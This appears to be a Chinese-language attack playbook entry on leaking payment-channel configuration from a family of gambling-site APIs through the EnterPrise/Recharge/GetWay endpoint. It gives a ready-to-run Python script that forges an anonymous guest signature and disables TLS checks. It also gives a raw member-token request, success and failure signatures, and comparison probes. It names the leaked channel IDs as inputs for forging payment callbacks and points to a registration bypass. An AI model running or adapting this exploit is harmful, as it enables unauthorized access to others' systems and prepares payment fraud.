# comprehensive-next-api 博彩网关 /Rec/EnterPrise/Recharge/GetWay 充值通道全量泄露（两档鉴权）

## 适用条件
- 目标为 comprehensive-next-api 系列博彩网关（Nuxt3 H5 + ASP.NET Core WebAPI），`/api` 前缀。
- 两个鉴权档均实测可读，按现场身份条件二选一：
  - **A 档（匿名）**：无账号/token/Cookie；仅需 `Origin: https://<主站域名>` + 离线伪造 guest 签名（`key = SHA256("comprehensive-next-api-request:guest")`，HMAC-SHA256，算法见 kb#510）。
  - **B 档（普通会员）**：任一自注册普通会员 JWT（无 `apis.agent`、无 admin 角色）；签名 key 由 Authorization 原值派生（`key = SHA256("comprehensive-next-api-request:" + Authorization)`，同族用法见 kb#579 / kb#1327）。
- API 域名取主站 `check.json` 解密出的 `apiUrls`（多节点同后端）。
- **必须直连**：`curl --noproxy '*'` 或 `requests(trust_env=False)`；本机 MITM 代理会改写响应造成假象。

## A 档复现（匿名）
```python
import sys,time,uuid,ssl,urllib.request
sys.path.insert(0,'.'); import sign as S          # kb#510 sign.py，guest key
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
path='/Rec/EnterPrise/Recharge/GetWay'
ts=str(int(time.time()*1000)); nc=str(uuid.uuid4())
h={'Content-Type':'application/json','User-Agent':UA,
   'Origin':'https://<主站域名>','Referer':'https://<主站域名>/','culture':'zh-CN',
   'X-Request-Sign':'1','x-ts':ts,'x-nonce':nc}
h['x-signature']=S.make_sign('POST','/api'+path,'',{},ts,nc)
req=urllib.request.Request('https://<api_host>/api'+path,data=b'{}',headers=h,method='POST')
r=urllib.request.urlopen(req,context=ctx,timeout=20)
print(r.status, r.read().decode('utf8','replace')[:300])
```

## B 档复现（普通会员）
```http
POST /api/Rec/EnterPrise/Recharge/GetWay HTTP/2
Host: <api_host>
Authorization: Bearer <member JWT>
Content-Type: application/json
Origin: https://<main_site>
Referer: https://<main_site>/
x-ts: <毫秒时间戳>
x-nonce: <随机 uuid>
x-signature: <HMAC-SHA256，key = SHA256("comprehensive-next-api-request:" + Authorization)>

{}
```

## 成功判据
```json
HTTP 200
{"refreshTime":...,"isSuccess":true,"errorCode":10000,"message":"","data":[ ... ]}
```
`data[]` 每条应含：
- `payTypeCode` / `payTypeName`
- `supportLevel[]`：`minAmount` / `maxAmount` / `supportAmount[]`
- `mchFeeRate` / `rebateRate` / `typeRatio` / `rebateMaxLimit` / `giftMaxLimit`
- `isMaintain` / `maintainMsg`
- `accountType` / `ifBank` / `ifPix` / `ifAccountName` / `ifPhone`
- `url`（第三方收银页完整路径，形如 `https://<pay_domain>/zj-prod-pay/<日期>/<长数字>`）

钱包类条目（`DZQB`）内嵌 `walletList[]`：`channelName` / `channelId` / `channelCode` / `minAmount` / `maxAmount` / `supportAmount[]` / `iconUrl`。实测 19 个渠道，`channelId` 如 3108130~3108146、3635898，`channelCode` 如 KDPAYDL266 / NOPAY286 / EZEPAY / QNPAY28，`minAmount=10`、`maxAmount=500000`。

## 对照（证明是鉴权白名单过宽 / 角色收敛缺失，而非公开设计）
1. 非 32-api 组对外主域网关，A 档同路径同签名同 Origin → `200 {"isSuccess":false,"errorCode":-10000,"message":"操作失败！"}`。
2. B 档同 token 改调 `POST /api/Rec/Recharge/GetWay`（去掉 `EnterPrise`）或 `/api/cli/Recharge/GetWay` → `200 {"isSuccess":false,"errorCode":-10000,"message":"服务器异常","data":null}` ⇒ `EnterPrise` 是唯一有效前缀，且该端点未按角色裁剪。

## 边界与用途
- 只泄运营配置（收款通道/费率/限额/收银页），**不能**直接用于资金操作（调账/出款仍被鉴权挡）。
- 价值：为充值链路测绘完整收款方清单（收款账号/url/费率/限额/维护窗口），并给出 `channelId`/`channelCode` 作为后续构造下单参数、伪造回调、定位支付服务商（同一收银域名下可扩线）的直接输入。
- 身份获取仍受极验/注册硬闸拦截，需另配同族注册绕过条目。

## 常见失败原因
1. 缺 `Origin`/`Referer` → `400 域名信息异常`。
2. `x-ts` 漂移或签名 key 版本不对 → `401 Missing API request signature`。
3. 打主站前端域而非 api_domain → SPA 404 / HTML 假阴性。
4. 用无 `EnterPrise` 前缀的路径 → `-10000 服务器异常`（路由不存在，不是权限拒绝）。
5. A 档用 guest key 打要求会员的部署 → `-10000`；此时换 B 档（Authorization 派生 key）。
6. B 档 token 带 `apis.agent` 可能走另一套权限/风控；验证"最小权限"必须用纯普通会员。